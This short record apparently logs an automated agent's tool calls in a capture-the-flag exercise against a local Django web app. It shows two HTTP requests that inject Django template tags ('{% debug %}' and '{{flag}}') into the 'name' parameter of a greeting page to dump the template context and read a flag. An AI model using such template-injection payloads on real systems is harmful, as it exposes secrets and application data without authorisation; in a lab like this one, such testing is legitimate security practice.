# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"greet_debug_tag","params":{"packet":"GET /greet/?name=%7B%25%20debug%20%25%7D HTTP/1.1\r\nHost: localhost:33053\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n","timeout":10},"reason":"用 Django {% debug %} 标签输出模板上下文，查找 flag 变量","tool_name":"do_http_request"},{"identifier":"greet_flag_var","params":{"packet":"GET /greet/?name=%7B%7Bflag%7D%7D HTTP/1.1\r\nHost: localhost:33053\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n","timeout":10},"reason":"直接渲染 context 变量 flag","tool_name":"do_http_request"}],"identifier":"greet_debug_and_flag"}
```

